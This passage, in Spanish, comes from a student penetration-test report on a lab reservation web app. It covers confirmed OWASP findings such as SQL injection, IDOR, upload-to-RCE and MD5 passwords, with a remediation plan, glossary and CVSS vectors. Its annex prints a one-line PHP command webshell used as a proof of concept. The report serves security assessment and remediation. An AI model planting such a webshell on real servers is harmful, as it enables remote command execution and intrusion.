| V-04 | Fuerza bruta sin bloqueo + contraseñas débiles | A07 Auth Failures | CWE-307/521 | 7.5 | Alto | Confirmado |
| V-07 | Contraseñas en MD5 sin sal | A02 Cryptographic Failures | CWE-916 | 7.5 | Alto | Confirmado |
| V-05 | Reserva "pagada" sin pago verificado | A04 Insecure Design | CWE-840 | 6.5 | Medio-Alto | Confirmado |
| V-03 | Fuga de versión, cabeceras ausentes, cookie sin HttpOnly | A05 Security Misconfiguration | CWE-16/200/1004 | 5.3 | Medio | Confirmado |

**Resumen:** 7 hallazgos confirmados en **6 categorías** del OWASP Top 10:2025 (A01, A02, A03, A04, A05, A07). 2 críticos, 3 altos, 2 medios.

- Gráfico por severidad: Crítico 2 · Alto 3 · Medio 2.
- Gráfico por categoría: A04 (2), A03 (1), A01 (1), A02 (1), A05 (1), A07 (1).

## 10. Conclusiones y recomendaciones _(3–4 pág. · Compañero)_

### 10.1 Patrones observados
- **Falta de validación de entradas:** la misma causa raíz (concatenación de entradas sin sanitizar)
  habilita la inyección SQL del login. Donde se usaron consultas parametrizadas (buscador, parámetros
  `id` casteados a entero) no hubo inyección — confirma que la práctica segura existe pero no se aplica
  de forma consistente.
- **Controles de autorización incompletos:** el panel admin está protegido, pero el detalle de
  reservas no verifica propiedad (IDOR). La autorización se aplica "a veces".
- **Confianza en el cliente:** el flujo de pago confía en la acción del usuario ("Confirmar sin
  pagar") sin validación en el servidor.
- **Endurecimiento ausente:** errores verbosos, versiones expuestas, cabeceras faltantes, cookies sin
  flags, contraseñas en MD5 y sin control de fuerza bruta.

### 10.2 Plan de remediación priorizado

| Prioridad | Hallazgo | Remediación | Esfuerzo | Impacto | Plazo |
|---|---|---|---|---|---|
| 1 | V-06 Upload→RCE | Validar tipo/extensión, renombrar, desactivar PHP en `/uploads/` | Bajo | Muy alto | Inmediato |
| 2 | V-01 SQLi login | Consultas preparadas (PDO/MySQLi) | Bajo | Muy alto | Inmediato |
| 3 | V-02 IDOR | Verificar propietario antes de mostrar la reserva | Bajo | Alto | 1–2 semanas |
| 4 | V-07 MD5 | `password_hash()` (bcrypt/argon2) + rehash en login | Medio | Alto | 2–4 semanas |
| 5 | V-04 Auth | Rate limiting, bloqueo, política de contraseñas | Medio | Alto | 2–4 semanas |
| 6 | V-05 Lógica pago | Verificar pago con pasarela real | Medio | Medio | 2–4 semanas |
| 7 | V-03 Misconfig | Cabeceras de seguridad, ocultar versión, `display_errors=Off`, flags de cookie | Bajo | Medio | 4–6 semanas |

### 10.3 Mejoras de arquitectura
- Adoptar una **capa de acceso a datos** con consultas preparadas de forma obligatoria.
- Centralizar la **autorización** (middleware de verificación de propiedad y rol).
- Almacenar los archivos subidos **fuera del document root** y servirlos con un manejador que nunca
  los interprete.
- Incorporar una **línea base de endurecimiento** (OWASP ASVS) y revisiones de seguridad en el ciclo
  de desarrollo (SAST/DAST antes de desplegar).

## 11. Anexos

### 11.1 Glosario
- **IDOR:** referencia directa a objeto insegura; acceder a datos de otro usuario manipulando un id.
- **RCE:** ejecución remota de código; correr comandos en el servidor objetivo.
- **SQLi:** inyección SQL; alterar consultas a la base de datos mediante entradas no sanitizadas.
- **CVSS:** sistema estándar de puntuación de severidad de vulnerabilidades.
- **CWE:** catálogo estándar de tipos de debilidad de software.
- **PoC:** prueba de concepto; demostración reproducible de una vulnerabilidad.

### 11.2 Scripts de PoC
- `evidencias/poc_scripts/idor_reservas_room404.py` — enumeración de reservas (IDOR, V-02).
- Webshell de PoC (V-06): `<?php echo "RCE_POC_ROOM404_OK"; ?>` y shell de comandos
  `<?php system($_GET['c']); ?>` (eliminados del servidor tras las pruebas).

### 11.3 Cálculos CVSS (vectores)
- V-01: `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` → 9.8
- V-06: `AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H` → 9.8
- V-02: `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N` → 6.5
- V-04: `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` → 7.5
- V-07: `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` → 7.5
- V-05: `AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N` → 6.5
- V-03: `AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:N` → 5.3

### 11.4 Evidencias
- **Capturas:** `evidencias/screenshots/` (nombradas por hallazgo).
- **Bitácora completa:** `bitacora/lab_notebook.md`.
- **Salidas de herramientas / proyecto de Burp:** `evidencias/tool_outputs/`, `evidencias/burp_zap/`.

### 11.5 Contribuciones de cada integrante
- **Roiner Durán:** reconocimiento, análisis y explotación (fases 2, 4, 5); informe técnico
  (metodología, reconocimiento, fichas de vulnerabilidades, post-explotación, matriz).
- **_(Compañero)_:** pre-engagement, modelado de amenazas, análisis de impacto y post-explotación
  (narrativa), informe ejecutivo, conclusiones y anexos.
- Ambos: pruebas conjuntas, bitácora y defensa.
